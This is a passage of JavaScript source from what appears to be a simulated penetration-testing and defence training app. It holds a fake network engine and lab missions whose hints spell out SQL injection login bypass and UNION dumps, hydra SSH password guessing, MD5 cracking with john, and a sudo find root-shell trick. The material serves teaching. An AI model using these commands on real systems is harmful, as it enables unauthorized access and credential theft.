        return { state: s3 ? "open" : "closed", host: h2, svc: s3, src };
      }
      if (!h2.fwAllows(src, port)) return { state: "filtered", host: h2, src };
      const s2 = h2.svcOn(port);
      return { state: s2 && s2.bind !== "127.0.0.1" ? "open" : "closed", host: h2, svc: s2, src };
    }
    /* ---- telemetry ---- */
    log(host, src, msg, meta = {}) {
      const t2 = meta.t || Date.now();
      const file = { auth: "/var/log/auth.log", web: "/var/log/nginx/access.log", fw: "/var/log/ufw.log", sys: "/var/log/syslog", proc: "/var/log/audit.log", mail: "/var/log/mail.log" }[src] || "/var/log/syslog";
      const line = src === "web" ? msg : `${syslogDate(t2)} ${host.name} ${msg}`;
      host.fs.append(file, line + "\n");
      const ev = { id: ++this.evid, t: t2, host: host.name, source: src, msg, sev: "info", ...meta };
      this.events.push(ev);
      if (this.events.length > 6e3) this.events.splice(0, 1e3);
      this.emit("log", { ev });
      return ev;
    }
    pkt(p) {
      this.packets.push({ no: this.packets.length + 1, t: Date.now(), ...p });
      if (this.packets.length > 3e3) this.packets.shift();
      this.emit("pkt");
    }
    /* ---- http ---- */
    async http(from, { url, method = "GET", headers = {}, body: body2 = "", cookies = {} }) {
      let u;
      try {
        u = new URL(/^\w+:\/\//.test(url) ? url : "http://" + url);
      } catch {
        return { status: 0, err: `Could not parse the address: ${url}` };
      }
      const srcH = typeof from === "string" ? null : from;
      const ip = this.resolve(u.hostname, srcH);
      if (!ip) return { status: 0, err: `Could not resolve host: ${u.hostname}` };
      const port = +u.port || (u.protocol === "https:" ? 443 : 80);
      const r = this.reach(from, ip, port);
      const lsn = this.listeners.get(`${ip}:${port}`);
      if (lsn?.http) {
        const q = u.pathname + u.search;
        lsn.http({ method, path: q, from: r.src, headers, body: body2 });
        this.emit("exfil", { url, path: q });
        return { status: 200, headers: {}, body: "ok" };
      }
      if (r.state === "unreachable") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: No route to host` };
      if (r.state === "filtered") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: Connection timed out` };
      if (r.state === "closed") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: Connection refused` };
      if (!r.svc.site) return { status: 0, err: `Received non-HTTP response from ${u.hostname}:${port}` };
      const form = Object.fromEntries(new URLSearchParams(body2));
      const req = { method, url: u, path: decodeURIComponent(u.pathname), q: Object.fromEntries(u.searchParams), form, headers, cookies, ip: r.src, tls: u.protocol === "https:" };
      if (!req.tls) {
        const head = `${method} ${u.pathname + u.search} HTTP/1.1\r
Host: ${u.host}\r
` + Object.entries(headers).map(([k, v]) => `${k}: ${v}\r
`).join("") + (Object.keys(cookies).length ? `Cookie: ${Object.entries(cookies).map((x) => x.join("=")).join("; ")}\r
` : "") + "\r\n" + body2;
        this.pkt({ src: r.src, dst: ip, proto: "HTTP", sport: rand(4e4, 6e4), dport: port, info: `${method} ${u.pathname + u.search} HTTP/1.1`, data: head });
      } else this.pkt({ src: r.src, dst: ip, proto: "TLSv1.3", sport: rand(4e4, 6e4), dport: port, info: "Application Data", data: Array.from({ length: 90 }, () => String.fromCharCode(rand(33, 250))).join("") });
      let res;
      try {
        res = await r.svc.site.handle(req, r.host);
      } catch (e) {
        res = { status: 500, body: `<h1>500 Internal Server Error</h1><pre>${e.message}</pre>` };
      }
      res = { status: 200, headers: {}, ...res };
      res.headers = { Server: `${r.svc.product.toLowerCase()}/${r.svc.version}`, "Content-Type": "text/html", ...res.headers };
      const ua = headers["User-Agent"] || "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0";
      this.log(r.host, "web", `${r.src} - - [${clfDate(Date.now())}] "${method} ${u.pathname + u.search} HTTP/1.1" ${res.status} ${String(res.body || "").length} "-" "${ua}"`, { ip: r.src, path: u.pathname + u.search, status: res.status, ua, method, body: body2, type: "http" });
      if (!req.tls) this.pkt({ src: ip, dst: r.src, proto: "HTTP", sport: port, dport: rand(4e4, 6e4), info: `HTTP/1.1 ${res.status}`, data: `HTTP/1.1 ${res.status}\r
` + Object.entries(res.headers).map(([k, v]) => `${k}: ${v}\r
`).join("") + "\r\n" + String(res.body || "").slice(0, 1500) });
      this.emit("http", { req, res, from: srcH?.name || from, host: r.host.name });
      return res;
    }
    /* run one command on a host without a terminal, returning its output */
    async run(host, user, line, extra = {}) {
      const sh = new Shell(this, host, user, { quiet: true, ...extra });
      let out = "";
      const code = await sh.exec(line, { out: (s2) => out += s2, prompt: async () => null, signal: extra.signal });
      return { out, code };
    }
  };
  var SHELLS = "/bin/bash";
  var Host = class {
    constructor(w, d) {
      Object.assign(this, { w, name: d.name, ips: d.ips || [d.ip], os: d.os || "Debian GNU/Linux 12", role: d.role || "", kind: d.kind || "server", fw: { on: false, def: "allow", rules: [], bans: /* @__PURE__ */ new Set() }, procs: [], svc: {}, fails: {}, sessions: [], pid: 1200, conns: [] });
      this.fs = new FS(Date.now() - 864e5 * 9);
      const fs = this.fs;
      for (const x of ["/bin", "/sbin", "/etc", "/home", "/opt", "/srv", "/usr/bin", "/usr/share", "/var/log/nginx", "/var/www", "/var/spool/cron", "/proc"]) fs.mkdirp(x);
      fs.mkdirp("/tmp").mode = 1023;
      fs.mkdirp("/root").mode = 448;
      this.users = {};
      this.addUser("root", { uid: 0, home: "/root", pass: d.rootPass || null });
      this.addUser("www-data", { uid: 33, home: "/var/www", shell: "/usr/sbin/nologin" });
      for (const [n, o] of Object.entries(d.users || {})) this.addUser(n, o);
      for (const b of [...BASE_BIN, ...d.attacker ? OFFENSIVE_BIN : [], ...d.bin || []]) fs.put("/usr/bin/" + b, `\x7FELF ${b}`, { mode: 493 });
      fs.put("/bin/bash", "\x7FELF bash", { mode: 493 });
      fs.put("/bin/sh", "\x7FELF sh", { mode: 493 });
      for (const b of ["sudo", "passwd", "su"]) fs.get("/usr/bin/" + b).mode = 2541;
      fs.put("/etc/hostname", this.name + "\n");
      fs.put("/etc/hosts", `127.0.0.1 localhost
${this.ips[0]} ${this.name}
`);
      fs.put("/etc/os-release", `PRETTY_NAME="${this.os}"
ID=${/Arch/.test(this.os) ? "arch" : "debian"}
`);
      fs.put("/etc/sudoers", `root ALL=(ALL:ALL) ALL
%sudo ALL=(ALL:ALL) ALL
${(d.sudoers || []).join("\n")}
`, { mode: 288 });
      fs.put("/etc/crontab", "# m h dom mon dow user command\n17 * * * * root cd / && run-parts /etc/cron.hourly\n");
      fs.mkdirp("/etc/cron.d");
      for (const f of ["auth.log", "syslog", "ufw.log", "audit.log"]) fs.put("/var/log/" + f, "", { mode: 416, group: "adm" });
      fs.put("/var/log/nginx/access.log", "", { mode: 416, group: "adm" });
      this.proc("root", "/sbin/init", { pid: 1 });
      this.proc("root", "/lib/systemd/systemd-journald", { pid: 312 });
      this.proc("root", "/usr/sbin/cron -f", { pid: 540 });
      for (const s2 of d.services || []) this.addSvc(s2);
      for (const [p, v] of Object.entries(d.files || {})) {
        if (typeof v === "string") fs.put(p, v);
        else {
          const { c: c3, ...o } = v;
          fs.put(p, c3, o);
        }
      }
      this.syncUsers();
    }
    addUser(n, o = {}) {
      const uid = o.uid ?? 1e3 + Object.keys(this.users).length - 2;
      const u = this.users[n] = { name: n, uid, home: o.home || "/home/" + n, shell: o.shell || SHELLS, pass: o.pass ?? null, groups: [n, ...o.groups || []], locked: !!o.locked, gecos: o.gecos || "" };
      if (!this.fs.get(u.home)) {
        this.fs.mkdirp(u.home);
        Object.assign(this.fs.get(u.home), { owner: n, group: n, mode: n === "root" ? 448 : 488 });
      }
      if (o.keys) {
        this.fs.mkdirp(u.home + "/.ssh", { owner: n, group: n, mode: 448 });
        this.fs.put(u.home + "/.ssh/authorized_keys", o.keys.map((k) => `ssh-ed25519 ${k}`).join("\n") + "\n", { owner: n, mode: 384 });
      }
      this.syncUsers();
      return u;
    }
    syncUsers() {
      const us = Object.values(this.users);
      this.fs.put("/etc/passwd", us.map((u) => `${u.name}:x:${u.uid}:${u.uid}:${u.gecos}:${u.home}:${u.shell}`).join("\n") + "\n", { mode: 420 });
      this.fs.put("/etc/shadow", us.map((u) => {
        const s2 = md52(this.name + u.name).slice(0, 8);
        return `${u.name}:${u.locked ? "!" : ""}${u.pass ? `$sim$${s2}$${sha2562(s2 + u.pass)}` : "*"}:20440:0:99999:7:::`;
      }).join("\n") + "\n", { mode: 416, group: "shadow" });
    }
    proc(user, cmd, o = {}) {
      const p = { pid: o.pid ?? (this.pid += rand(3, 40)), user, cmd, cpu: o.cpu ?? 0, mem: o.mem ?? +(Math.random() * 1.4).toFixed(1), start: Date.now(), ...o };
      this.procs.push(p);
      return p;
    }
    kill(pid) {
      const i = this.procs.findIndex((p3) => p3.pid === pid);
      if (i < 0) return false;
      const [p] = this.procs.splice(i, 1);
      this.conns = this.conns.filter((x) => x.pid !== pid);
      p.onKill?.();
      this.w.emit("kill", { host: this.name, proc: p });
      return true;
    }
    addSvc(s2) {
      const v = this.svc[s2.name] = { product: s2.name, version: "1.0", active: true, enabled: true, user: "root", bind: "0.0.0.0", ...s2 };
      if (s2.name === "ssh") {
        v.port ??= 22;
        v.product = "OpenSSH";
        v.version = s2.version || "9.2p1";
        v.cmd = "/usr/sbin/sshd -D";
        if (!this.fs.get("/etc/ssh/sshd_config")) this.fs.put("/etc/ssh/sshd_config", `# OpenSSH server settings
Port 22
PermitRootLogin ${s2.root ?? "yes"}
PasswordAuthentication ${s2.passwords ?? "yes"}
PubkeyAuthentication yes
MaxAuthTries 6
`);
      }
      if (s2.name === "nginx") {
        v.port ??= 80;
        v.product = "nginx";
        v.version = s2.version || "1.22.1";
        v.user = "www-data";
        v.cmd = "nginx: worker process";
      }
      if (v.active) this.startSvc(s2.name);
      return v;
    }
    startSvc(n) {
      const v = this.svc[n];
      if (!v) return false;
      this.stopSvc(n);
      v.active = true;
      v.pid = this.proc(v.user, v.cmd || v.product, {}).pid;
      if (n === "ssh") this.sshConf = this.parseConf("/etc/ssh/sshd_config");
      v.site?.reload?.(this);
      this.w.emit("svc", { host: this.name, name: n, active: true });
      return true;
    }
    stopSvc(n) {
      const v = this.svc[n];
      if (!v) return false;
      if (v.pid) this.procs = this.procs.filter((p) => p.pid !== v.pid);
      v.active = false;
      v.pid = null;
      this.w.emit("svc", { host: this.name, name: n, active: false });
      return true;
    }
    parseConf(p) {
      const o = {};
      for (const l of this.fs.read(p).split("\n")) {
        const m2 = l.trim().match(/^([\w.]+)\s*[=\s]\s*(.+)$/);
        if (m2 && !l.trim().startsWith("#")) o[m2[1].toLowerCase()] ??= m2[2].trim().toLowerCase();
      }
      return o;
    }
    svcOn(port) {
      return Object.values(this.svc).find((s2) => s2.active && s2.port === +port);
    }
    /* firewall: first matching rule wins, exactly like ufw */
    fwAllows(src, port) {
      if (this.isolated && src !== "10.10.20.5") return false;
      if (this.fw.bans.has(src)) return false;
      if (!this.fw.on) return true;
      for (const r of this.fw.rules) if (inCidr(src, r.from) && (r.port === "any" || +r.port === +port)) {
        return r.act !== "deny" && r.act !== "reject";
      }
      return this.fw.def === "allow";
    }
    /* ssh authentication with real-looking logs */
    sshAuth(name, { pass, key } = {}, src) {
      const c3 = this.sshConf || {}, u = this.users[name], port = rand(32e3, 6e4), id = rand(2e3, 9e3);
      const fail = (reason) => {
        if (reason !== "method") {
          this.w.log(this, "auth", `sshd[${id}]: Failed password for ${u ? "" : "invalid user "}${name} from ${src} port ${port} ssh2`, { ip: src, user: name, type: "ssh_fail", sev: "low" });
          const f = this.fails[src] = (this.fails[src] || []).filter((t2) => Date.now() - t2 < 6e5);
          f.push(Date.now());
          if (this.svc.fail2ban?.active && f.length >= (+this.parseConf("/etc/fail2ban/jail.local").maxretry || 5) && !this.fw.bans.has(src)) {
            this.fw.bans.add(src);
            this.w.log(this, "sys", `fail2ban.actions: NOTICE [sshd] Ban ${src}`, { ip: src, type: "ban", sev: "low" });
            this.w.emit("fw", { host: this.name });
          }
        }
        return { ok: false, reason };
      };
      if (name === "root" && c3.permitrootlogin === "no") return fail("denied");
      if (key) {
        const ak = u && this.fs.read(u.home + "/.ssh/authorized_keys");
        if (!u || u.nologin || !ak || !ak.includes(key) || c3.pubkeyauthentication === "no") return { ok: false, reason: "key" };
      } else {
        if (c3.passwordauthentication === "no") return fail("method");
        if (!u || u.locked || !u.pass || u.pass !== pass || name === "root" && c3.permitrootlogin === "prohibit-password") return fail("password");
      }
      this.w.log(this, "auth", `sshd[${id}]: Accepted ${key ? "publickey" : "password"} for ${name} from ${src} port ${port} ssh2`, { ip: src, user: name, type: "ssh_ok", sev: "info" });
      this.w.log(this, "auth", `sshd[${id}]: pam_unix(sshd:session): session opened for user ${name}`, { ip: src, user: name, type: "session" });
      const p = this.proc(name, `sshd: ${name}@pts/${this.sessions.length}`, { src });
      this.conns.push({ pid: p.pid, local: `${this.ips[0]}:22`, peer: `${src}:${port}`, prog: "sshd" });
      this.sessions.push({ user: name, src, t: Date.now(), pid: p.pid });
      this.w.emit("login", { host: this.name, user: name, src, how: key ? "key" : "password" });
      return { ok: true, pid: p.pid };
    }
  };

  // src/engine/kit.js
  var YEARS = ["2024", "2025", "2026"];
  var NOUN = "summer winter autumn spring dragon monkey shadow football sunshine princess master welcome charlie freedom whatever trustno hunter ranger buster killer pepper ginger cookie banana orange purple silver golden diamond phoenix tiger falcon eagle panda rabbit turtle dolphin mustang ferrari yamaha guitar soccer hockey tennis baseball coffee chocolate butterfly rainbow flower garden mountain river ocean island forest thunder lightning blizzard volcano rocket galaxy pirate wizard knight castle".split(" ");
  var WORDS = ["123456", "password", "12345678", "qwerty", "123456789", "letmein", "admin", "iloveyou", "abc123", "password1", ...NOUN.flatMap((n) => [n, n + "1", n + "123", ...YEARS.map((y) => n + y)])];
  var DIRS = "images css js img assets static uploads files login logout search products reviews about contact blog api v1 test dev old new tmp backup backups admin administrator config private secret docs download invoice robots.txt .git .env server-status phpmyadmin cgi-bin status health".split(" ");
  var strong = () => `${pick(["Copper", "Velvet", "Quartz", "Maple", "Harbor"])}-${pick(["otter", "lantern", "anvil", "comet", "thistle"])}-${rand(100, 999)}-${pick(["kite", "moss", "drum", "fern"])}`;
  var weak = () => pick(WORDS.slice(30));
  var mkFlag = () => `FLAG{${Array.from({ length: 12 }, () => "0123456789abcdef"[rand(0, 15)]).join("")}}`;
  function newWorld(o) {
    const w = new World(o);
    w.data.words = new Set(WORDS);
    return w;
  }
  function attacker(w, x = {}) {
    return w.addHost({
      name: "tayri",
      ip: "10.10.14.5",
      os: "TAyriBox workstation (Arch-style)",
      role: "Your machine",
      kind: "you",
      attacker: true,
      users: { learner: { pass: "learner", groups: ["sudo", "adm"] } },
      sudoers: ["learner ALL=(ALL) NOPASSWD: ALL"],
      ...x,
      files: { "/usr/share/wordlists/common.txt": WORDS.join("\n") + "\n", "/usr/share/wordlists/dirs.txt": DIRS.join("\n") + "\n", "/home/learner/.ssh/id_ed25519": { c: "-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-learner\n-----END OPENSSH PRIVATE KEY-----\n", owner: "learner", mode: 384 }, "/home/learner/README.txt": { c: "This is your lab machine. Everything you can reach from here is simulated.\nWordlists: /usr/share/wordlists\n", owner: "learner" }, ...x.files || {} }
    });
  }
  var SOC_KEY = "KEY-soc";
  function soc(w, x = {}) {
    const h2 = w.addHost({
      name: "soc",
      ip: "10.10.20.5",
      ips: ["10.10.20.5", "10.10.10.5"],
      role: "Your defense console",
      kind: "you",
      os: "TAyriBox SOC (Arch-style)",
      users: { analyst: { pass: "analyst", groups: ["sudo", "adm"] } },
      sudoers: ["analyst ALL=(ALL) NOPASSWD: ALL"],
      bin: ["isolate", "nmap", "hashid", "john", "whois", "submit"],
      ...x,
      files: { "/usr/share/wordlists/common.txt": WORDS.join("\n") + "\n", "/home/analyst/.ssh/id_ed25519": { c: `-----BEGIN OPENSSH PRIVATE KEY-----
${SOC_KEY}
-----END OPENSSH PRIVATE KEY-----
`, owner: "analyst", mode: 384 }, ...x.files || {} }
    });
    return h2;
  }
  var opsUser = { ops: { keys: [SOC_KEY], groups: ["sudo", "adm"], gecos: "Operations" } };
  var opsSudo = ["ops ALL=(ALL) NOPASSWD: ALL"];
  function shopHost(w, o = {}) {
    const site = new ShopSite(o.site);
    const h2 = w.addHost({ name: o.name || "web01", ips: o.ips || ["10.10.10.20"], dns: o.dns || ["shop.tayri.lab"], role: "Web shop", os: "Debian GNU/Linux 12", users: { ...o.users || {} }, sudoers: o.sudoers, services: [{ name: "ssh", ...o.ssh || {} }, { name: "nginx", site }, ...o.services || []], bin: o.bin, files: { ...ShopSite.files(o.conf), ...o.files || {} } });
    h2.site = site;
    site.reload(h2);
    return h2;
  }
  function detectors(w) {
    w.rules = STOCK_RULES.map((r) => ({ ...r }));
    w.detector = new Detector(w);
  }
  var CUSTOMERS = ["198.51.100.14", "198.51.100.27", "198.51.100.63", "198.51.100.88"];
  function customers(w, url = "http://shop.tayri.lab", ms = 2600) {
    w.data.uptime = { ok: 0, bad: 0 };
    const P = ["/", "/products?category=bags", "/products?category=camp", "/reviews", "/search?q=rope", "/download?file=stove.txt"];
    return w.every(ms, async () => {
      const r = await w.http(pick(CUSTOMERS), { url: url + pick(P) });
      r.status && r.status < 500 ? w.data.uptime.ok++ : w.data.uptime.bad++;
      w.emit("uptime");
    });
  }

  // src/ui/session.js
  var Session = class {
    constructor({ w, mission, entry, targets = [], flags = [], kind }) {
      this.w = w;
      this.mission = mission;
      this.entry = entry;
      this.kind = kind;
      this.targets = targets.length ? targets : mission?._flag ? [{ name: mission.title, flag: mission._flag }] : [];
      this.validFlags = /* @__PURE__ */ new Set([...flags, ...mission?._flag ? [mission._flag] : [], ...this.targets.map((t2) => t2.flag)]);
      this.flagsFound = /* @__PURE__ */ new Set();
      this.terms = [];
      this.progress = mission ? new Progress(w) : null;
      this._won = false;
      this._handlers = [];
      this._offFlag = w.on((e) => {
        if (e.type === "flag" && !e.handled) {
          e.handled = true;
        }
      });
      this.wireSubmit();
    }
    wireSubmit() {
      const self = this;
      COMMANDS.submit.run = (x) => {
        const v = (x.args[0] || "").trim();
        if (!v) {
          x.err("usage: submit FLAG{...}\n");
          return 1;
        }
        const ok = self.validFlags.has(v);
        const dup = self.flagsFound.has(v);
        if (ok) self.flagsFound.add(v);
        x.w.emit("flag", { v, ok, dup });
        x.out((ok ? "\x1B[32m" : "\x1B[31m") + (ok ? dup ? "Already captured \u2014 nice." : "Correct! Flag accepted." : "That is not a valid flag for this lab.") + "\x1B[0m\n");
        self.onFlag?.(v, ok);
        return ok ? 0 : 1;
      };
    }
    stepDone(i) {
      if (!this.mission) return false;
      try {
        return !!this.mission.steps[i].check(this.progress);
      } catch {
        return false;
      }
    }
    win() {
      if (this._won) return;
      this._won = true;
      this.onWin?.();
    }
    dispose() {
      this._offFlag?.();
      this.progress?.dispose();
      this.w.dispose();
    }
  };

  // src/missions/missions.js
  var flagFor = (slug) => `FLAG{${slug}-${Array.from({ length: 6 }, () => "0123456789abcdef"[rand(0, 15)]).join("")}}`;
  var MISSIONS = [];
  var add = (m2) => {
    MISSIONS.push(m2);
    return m2;
  };
  add({
    id: "term-1",
    track: "Foundations",
    level: 1,
    time: 8,
    title: "Find your way around the shell",
    brief: `Every tool in this app runs from a terminal, so start here. You are **learner** on your own TAyriBox machine. Nothing you do on this network touches a real computer.

You will move between folders, read files, and follow a trail of clues to a flag. A **flag** looks like \`FLAG{...}\`; you hand it in with \`submit\`.`,
    build(w) {
      const flag = this._flag = flagFor("first-steps");
      attacker(w, { files: {
        "/home/learner/welcome.txt": { c: `Welcome to TAyriBox.

Step around with cd and ls. Read files with cat.
There is a note for you in the /home/learner/notes folder.
`, owner: "learner" },
        "/home/learner/notes/day1.md": { c: `# Day 1
The part of the flag you need is kept in a hidden file.
Hidden files start with a dot. Try:  ls -la ~
`, owner: "learner" },
        "/home/learner/.secret": { c: `Nice, you found it.
The flag is: ${flag}
Hand it in with:  submit ${flag}
`, owner: "learner" }
      } });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Print your current folder, then list what is in it.", hint: "pwd shows where you are. ls lists files.", check: (p) => p.ran(/\bpwd\b/) && p.ran(/\bls\b/) },
      { do: "Read welcome.txt.", hint: "cat welcome.txt", check: (p) => p.out(/Welcome to TAyriBox/, /cat/) },
      { do: "Go into the notes folder and read day1.md.", hint: "cd notes, then cat day1.md", check: (p) => p.out(/hidden file/, /cat/) },
      { do: "List hidden files in your home folder and read the hidden one.", hint: "ls -la ~ shows dotfiles. Then cat ~/.secret", check: (p) => p.out(/the flag is/i, /cat|less|more/) },
      { do: "Submit the flag.", hint: "submit FLAG{...}", check: (p) => p.flag(void 0) || p.flags.size > 0 }
    ]
  });
  add({
    id: "term-2",
    track: "Foundations",
    level: 1,
    time: 10,
    title: "Search and sort text like a pro",
    brief: `Security work is mostly reading text: logs, config files, lists. Three tools do most of it:

- **grep** keeps only the lines that match
- **cut / awk** pull out columns
- **sort | uniq -c** counts how often something repeats

A web server log is waiting for you. Find out who hit it hardest.`,
    build(w) {
      const flag = this._flag = flagFor("log-reading");
      const ips = ["198.51.100.14", "198.51.100.27", "203.0.113.66", "198.51.100.14", "203.0.113.66", "203.0.113.66", "198.51.100.63", "203.0.113.66", "203.0.113.66", "198.51.100.14"];
      const log = ips.map((ip, i) => `${ip} - - [25/Dec/2026:10:${String(10 + i).padStart(2, "0")}:00 +0000] "GET /products HTTP/1.1" 200 812`).join("\n") + "\n" + `203.0.113.66 - - [25/Dec/2026:10:30:00 +0000] "GET /admin HTTP/1.1" 403 20
`.repeat(14);
      attacker(w, { files: {
        "/home/learner/access.log": { c: log, owner: "learner" },
        "/home/learner/HINT.txt": { c: `The flag is ${flag}
But first: which single IP address made the most requests?
Try:  awk '{print $1}' access.log | sort | uniq -c | sort -rn
`, owner: "learner" }
      } });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Count how many lines are in access.log.", hint: "wc -l access.log", check: (p) => p.ran(/wc .*access\.log/) },
      { do: "Show only the lines where someone was blocked with a 403.", hint: 'grep " 403 " access.log', check: (p) => p.out(/403/, /grep/) },
      { do: "List every IP address that appears, with a count, busiest first.", hint: "awk '{print $1}' access.log | sort | uniq -c | sort -rn", check: (p) => p.out(/\d+\s+203\.0\.113\.66/, /uniq|sort/) },
      { do: "Read HINT.txt and submit the flag.", hint: "cat HINT.txt, then submit FLAG{...}", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "recon-1",
    track: "Attack",
    level: 2,
    time: 12,
    title: "Map a network you were handed",
    brief: `A client gives you one address range and says "tell us what is exposed." This is **reconnaissance**: before you touch anything, you find out what is there.

You will use **nmap** to find live hosts, then their open ports, then the software on each port. The scope is \`10.10.10.0/24\` only.`,
    build(w) {
      const flag = this._flag = flagFor("recon");
      attacker(w);
      shopHost(w, { name: "web01", ips: ["10.10.10.20"], dns: ["shop.tayri.lab"], site: { comment: `scope note: the only flag here is ${flag}`, secret: flag } });
      w.addHost({ name: "files01", ips: ["10.10.10.30"], dns: ["files.tayri.lab"], role: "File server", services: [{ name: "ssh" }, { name: "smb", port: 445, product: "Samba", version: "4.17.12", banner: "Samba smbd 4.17.12\n" }], users: { mira: { pass: strong() } } });
      w.addHost({ name: "db01", ips: ["10.10.10.40"], role: "Database", services: [{ name: "ssh" }, { name: "mysql", port: 3306, product: "MySQL", version: "8.0.35", bind: "127.0.0.1" }] });
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Find every live host in 10.10.10.0/24 (a ping sweep, no port scan yet).", hint: "nmap -sn 10.10.10.0/24", check: (p) => p.okRan(/nmap .*-sn .*10\.10\.10\.0\/24/) && p.out(/10\.10\.10\.30/) },
      { do: "Scan web01 (10.10.10.20) and identify the software and version on each open port.", hint: "nmap -sV 10.10.10.20", check: (p) => p.out(/80\/tcp\s+open[\s\S]*nginx/, /nmap/) && p.out(/OpenSSH/, /nmap/) },
      { do: "The database on db01 has MySQL, but is it reachable from outside? Scan port 3306 on 10.10.10.40.", hint: "nmap -p 3306 10.10.10.40 \u2014 a service bound to 127.0.0.1 shows closed from the network.", check: (p) => p.out(/3306\/tcp\s+(closed|filtered)/, /nmap/) },
      { do: "The web shop left a note in its home page source. Fetch the page and read the HTML comment, then submit the flag.", hint: "curl -s http://10.10.10.20/ and look for a line starting with <!--", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "web-sqli",
    track: "Attack",
    level: 3,
    time: 18,
    title: "Break a login with SQL injection",
    brief: `The Tayri Gear shop builds its database queries by gluing your input straight into the text. That is the classic mistake behind **SQL injection**.

You will first make the app show you its query by breaking it, then log in as the admin without a password, then read the whole user table. Everything happens against the simulated shop at \`shop.tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("sqli");
      attacker(w);
      this._admin = "autumn" + pick(["2024", "2025"]);
      shopHost(w, { site: { users: [{ name: "admin", pass: this._admin, role: "admin" }, { name: "nora", pass: weak(), role: "customer" }], secret: `Admin area unlocked. ${flag}` } });
      customers(w);
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Visit the products page with a category, then add a single quote to the category to break the query. Get the app to print a SQL error.", hint: `curl -s "http://shop.tayri.lab/products?category=bags'"`, check: (p) => p.out(/SQL error/, /curl/) },
      { do: "Log in as admin without knowing the password. Send user=  admin' -- -  and any password.", hint: `curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login  \u2014 the -- comments out the password check. A 302 redirect means it worked.`, check: (p) => p.out(/Location: \/admin|^HTTP.*302/m, /login/) },
      { do: "Dump every user name and password hash through the products page using UNION SELECT.", hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, check: (p) => p.out(/[a-f0-9]{32}/, /UNION SELECT/i) },
      { do: "Crack the admin hash you found (it is MD5) with john and the common wordlist.", hint: 'Save the hash to a file: echo "admin:THEHASH" > h.txt  then  john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt', check: (p) => p.out(new RegExp(p._mission?._admin || "autumn"), /john|hashcat/) || p.w.data._cracked },
      { do: "Log into the admin area properly with the cracked password and read the flag, then submit it.", hint: `curl to /login with the real password, keep the session cookie, then curl /admin with -b "session=..."`, check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "creds-1",
    track: "Attack",
    level: 3,
    time: 16,
    title: "From a weak password to a shell",
    brief: `People reuse weak passwords. You found a user name, **deploy**, on the web server. Now you will guess the password with **hydra**, log in over SSH, and look around.

This mission also shows the defender's side of the same event: your guessing will light up the logs. Watch how loud you are.`,
    build(w) {
      const flag = this._flag = flagFor("ssh-foothold");
      attacker(w);
      const h2 = shopHost(w, {
        users: { deploy: { pass: "dragon2025", groups: ["sudo"], gecos: "Deploy user" } },
        files: { "/home/deploy/user.txt": { c: `${flag}
`, owner: "deploy" }, "/home/deploy/notes.txt": { c: "reminder: rotate my password, it is far too simple\n", owner: "deploy" } }
      });
      detectors(w);
      customers(w);
      return { entry: { host: "tayri", user: "learner" } };
    },
    steps: [
      { do: "Confirm SSH is open on the shop host.", hint: "nmap -p 22 shop.tayri.lab", check: (p) => p.out(/22\/tcp\s+open/, /nmap/) },
      { do: 'Guess the password for the user "deploy" over SSH with hydra and the common wordlist.', hint: "hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab", check: (p) => p.out(/login:\s*deploy\s+password:/, /hydra/) },
      { do: "Log in over SSH as deploy with the password you found.", hint: "ssh deploy@shop.tayri.lab \u2014 type the password when asked.", check: (p) => p.asUser("deploy", /./) && p.cmds.some((c3) => c3.now?.host === "web01") },
      { do: "Read user.txt in the deploy home folder and submit the flag.", hint: "cat ~/user.txt once you are logged in", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "privesc-1",
    track: "Attack",
    level: 4,
    time: 16,
    title: "Become root with a sudo mistake",
    brief: `You have a shell as **deploy** on the web server. A normal user, for now. **Privilege escalation** is turning that into full control.

Administrators often grant sudo too broadly. You will read what deploy is allowed to run as root, spot the mistake, and use it to become root and read the final flag.`,
    build(w) {
      const flag = this._flag = flagFor("root");
      attacker(w);
      shopHost(w, {
        users: { deploy: { pass: "dragon2025", gecos: "Deploy" } },
        sudoers: ["deploy ALL=(ALL) NOPASSWD: /usr/bin/find"],
        files: { "/root/root.txt": { c: `${flag}
Great work. find can run any command with -exec, so "sudo find" as root is "root shell".
`, owner: "root", mode: 384 } }
      });
      return { entry: { host: "tayri", user: "learner" }, autorun: "ssh deploy@shop.tayri.lab", autoAnswers: ["dragon2025"] };
    },
    steps: [
      { do: "You are deploy on web01. List what you are allowed to run with sudo.", hint: "sudo -l", check: (p) => p.onHost("web01", /sudo -l/) && p.out(/NOPASSWD.*find/, /sudo -l/) },
      { do: "deploy can run find as root. find can launch any program with -exec. Use it to get a root shell.", hint: "sudo find . -maxdepth 0 -exec /bin/bash -p \\;", check: (p) => p.cmds.some((c3) => c3.now?.host === "web01" && c3.now?.user === "root") || p.events(/uid change/, { host: "web01" }) },
      { do: "As root, read /root/root.txt and submit the flag.", hint: "cat /root/root.txt", check: (p) => p.flags.size > 0 }
    ]
  });
  add({
    id: "def-harden",
    track: "Defense",
    level: 2,
    time: 16,
    title: "Lock down an SSH server",
    brief: `You are **ops** on a freshly built server. Right now it lets anyone try to log in as root with a password, and the firewall is off. Your job is to harden it before it goes live.

You will turn off root SSH login, require keys instead of passwords, turn on the firewall allowing only SSH and HTTPS, and restart the service. A checker on the host verifies each change.`,
    build(w) {
      const flag = this._flag = flagFor("hardened");
      soc(w);
      w.addHost({
        name: "web01",
        ips: ["10.10.10.20", "10.10.20.20"],
        dns: ["shop.tayri.lab"],
        users: { ...opsUser },
        sudoers: opsSudo,
